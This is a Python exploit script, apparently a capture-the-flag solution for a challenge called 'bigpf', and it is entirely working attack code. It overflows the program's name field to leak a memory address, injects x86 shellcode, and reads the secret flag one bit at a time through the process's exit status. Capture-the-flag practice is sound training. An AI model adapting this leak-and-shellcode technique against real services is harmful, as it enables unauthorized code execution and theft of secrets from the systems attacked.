```python
#! /usr/bin/env python

from dpf import *
target.arch = Architecture.x86


def leak_byte(offset):
    v = 0
    for bit in range(8):
        while True:
            f = Flow.execute('./bigpf')
            # f = Flow.connect_tcp('bigprisonfence.termsec.net', 49782)

            f.until('NAME PROGRAM\n')
            f.writeline('A' * 32)
            line = f.readline().strip()
            if len(line) != 45:
                # address contains a nul byte, retry
                print 'Retrying, flag address contains NUL'
                f.kill()
                continue
            flag_addr = U(line[-4:])

            f.until('LOAD PROGRAM\n')
            shellcode = asm('''
                mov   eax,        0x%08x
                xor   ebx,        ebx
                test  byte [eax], 0x%02x
                sete  bl
                xor   eax,        eax
                inc   al
                int   0x80
            ''' % (flag_addr + offset, 1 << bit))
            f.write(P32(len(shellcode)) + shellcode, echo=False)

            try:
                line = f.readline()
                v |= 1 << bit
            except EOFError:
                pass
            break
    return chr(v)


flag = ''
o = len(flag)
while True:
    flag += leak_byte(o)
    if flag[-1] == '}':
        break
    o += 1

print flag
```